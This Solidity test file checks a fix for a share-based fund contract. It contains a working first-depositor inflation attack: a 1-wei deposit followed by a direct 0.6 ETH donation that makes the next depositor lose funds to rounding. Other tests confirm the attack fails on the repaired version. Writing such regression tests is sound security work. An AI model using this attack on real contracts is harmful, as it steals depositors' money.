// SPDX-License-Identifier: Apache-2.0
pragma solidity 0.8.35;

import {Fund} from "contracts/fund/Fund.sol";
import {Fund as FundRepaired} from "contracts/fund/FundRepaired.sol";
import {expectReason} from "test/Reason.sol";

contract Saver {
    function put(Fund target) external payable returns (uint256 units) {
        return target.buy{value: msg.value}();
    }

    function take(Fund target, uint256 units) external {
        target.sell(units);
    }

    receive() external payable {}
}

contract FundTest {
    /// The attack. It reverts when the attacker does not get what the attack is after.
    function attack(Fund target) external {
        Saver attacker = new Saver();
        Saver saver = new Saver();

        // The attacker makes the smallest first deposit the contract takes, then sends 0.6 ETH straight in.
        // The broken version takes 1 wei. The repaired one locks 1,000 wei, so there it is 1,001.
        uint256 small = 1;
        uint256 units;
        try attacker.put{value: small}(target) returns (uint256 got) {
            units = got;
        } catch {
            small = 1001;
            units = attacker.put{value: small}(target);
        }
        (bool ok, ) = address(target).call{value: 0.6 ether}("");
        require(ok, "the contract took no money");

        // The next saver puts in 1 ETH, and then both take their money out.
        uint256 theirs = saver.put{value: 1 ether}(target);
        attacker.take(target, units);
        saver.take(target, theirs);

        require(address(attacker).balance > small + 0.6 ether, "the attacker made no profit");
        require(address(saver).balance < 0.9 ether, "the next saver lost little or nothing");
    }

    function test_attack_works_on_fund() external {
        this.attack(new Fund());
    }

    /// The same steps against the repaired version. The reason is compared too, so a test that breaks by accident does not count.
    function test_same_attack_fails_on_repaired_fund() external {
        try this.attack(Fund(payable(address(new FundRepaired())))) {
            revert("the attack still works");
        } catch Error(string memory reason) {
            expectReason(reason, "the attacker made no profit");
        }
    }

    function test_repaired_fund_still_works() external {
        Fund fund = Fund(payable(address(new FundRepaired())));
        Saver first = new Saver();
        Saver second = new Saver();
        uint256 a = first.put{value: 1 ether}(fund);
        uint256 b = second.put{value: 2 ether}(fund);

        first.take(fund, a);
        second.take(fund, b);
        // Up to 1,001 wei may stay behind, from rounding and from what the repair locks.
        require(address(first).balance >= 1 ether - 1001, "the first saver lost money");
        require(address(second).balance >= 2 ether - 1001, "the second saver lost money");
    }
}
